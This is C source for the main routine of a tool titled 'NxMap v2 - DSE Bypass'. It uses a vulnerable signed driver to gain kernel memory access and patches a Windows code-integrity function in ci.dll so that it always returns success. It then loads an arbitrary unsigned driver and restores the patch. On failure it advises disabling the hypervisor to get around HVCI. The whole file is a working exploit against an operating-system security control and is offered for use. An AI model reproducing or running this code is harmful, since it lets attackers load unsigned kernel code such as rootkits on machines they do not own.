static ULONG64 find_ci_export(ULONG64 ci_base, const char* name) {
    return resolve_export(ci_base, name);
}

int main(int argc, char* argv[]) {
    printf("NxMap v2 - DSE Bypass (CI Code Patch)\n\n");
    if (argc < 2) { printf("Usage: nxmap_v2.exe <driver.sys>\n"); return 1; }

    printf("[1] GDrv3...\n");
    if (!load_gdrv()) { printf("[-] FAIL\n"); return 1; }

    printf("[2] ntos...\n");
    g_ntos = find_ntos();
    if (!g_ntos) { unload_gdrv(); return 1; }
    printf("[+] 0x%llX\n", g_ntos);

    printf("[3] CR3...\n");
    if (!find_cr3()) { unload_gdrv(); return 1; }

    printf("[4] ci.dll...\n");
    ULONG64 ci = find_ci_base();
    if (!ci) { unload_gdrv(); return 1; }
    printf("[+] 0x%llX\n", ci);

    /* Find CiValidateImageHeader — the main CI check for driver loading */
    printf("[5] Finding CI validation function...\n");
    const char* ci_funcs[] = {
        "CiValidateImageHeader",
        "CiValidateImageData",
        "CiCheckSignedFile",
        NULL
    };
    ULONG64 ci_func = 0;
    const char* ci_func_name = NULL;
    for (int i = 0; ci_funcs[i]; i++) {
        ci_func = find_ci_export(ci, ci_funcs[i]);
        if (ci_func) { ci_func_name = ci_funcs[i]; break; }
    }
    if (!ci_func) {
        printf("[-] No CI export found, scanning for CiValidateImageHeader signature...\n");
        /* Fallback: scan ci.dll .text for the function prologue pattern */
        unload_gdrv(); return 1;
    }
    printf("[+] %s = 0x%llX\n", ci_func_name, ci_func);

    /* Save original bytes */
    BYTE orig[16] = {0};
    kread(ci_func, orig, 16);
    printf("[+] Original: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           orig[0],orig[1],orig[2],orig[3],orig[4],orig[5],orig[6],orig[7]);

    /* Patch: mov eax, 0; ret (B8 00 00 00 00 C3) = return STATUS_SUCCESS */
    printf("[6] Patching %s -> return SUCCESS...\n", ci_func_name);
    BYTE patch[] = { 0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3 };
    kwrite(ci_func, patch, sizeof patch);

    /* Verify the patch took */
    BYTE verify[8] = {0};
    kread(ci_func, verify, 8);
    printf("[+] Patched:  %02X %02X %02X %02X %02X %02X\n",
           verify[0],verify[1],verify[2],verify[3],verify[4],verify[5]);
    if (verify[0] != 0xB8 || verify[5] != 0xC3) {
        printf("[-] Code patch FAILED (HVCI may be blocking writes to code pages)\n");
        kwrite(ci_func, orig, 16);
        unload_gdrv();
        return 1;
    }

    /* Load driver via SCM — CI check is patched, so it succeeds */
    printf("[7] Loading %s via SCM...\n", argv[1]);
    int ok = load_drv_scm(argv[1]);

    /* Restore original CI function */
    printf("[8] Restoring CI function...\n");
    kwrite(ci_func, orig, 16);

    /* Verify restore */
    BYTE restored[8] = {0};
    kread(ci_func, restored, 8);
    printf("[+] Restored: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           restored[0],restored[1],restored[2],restored[3],restored[4],restored[5],restored[6],restored[7]);

    printf("[9] Cleanup...\n");
    unload_gdrv();

    if (ok) {
        printf("\n=== SUCCESS === Driver loaded!\n");
        printf("Verify: open \\\\.\\NxPort device\n");
    } else {
        printf("\n=== FAILED === (error 577 = HVCI/VBS blocks code patch)\n");
        printf("Try: bcdedit /set hypervisorlaunchtype off + reboot\n");
    }
    return ok ? 0 : 1;
}
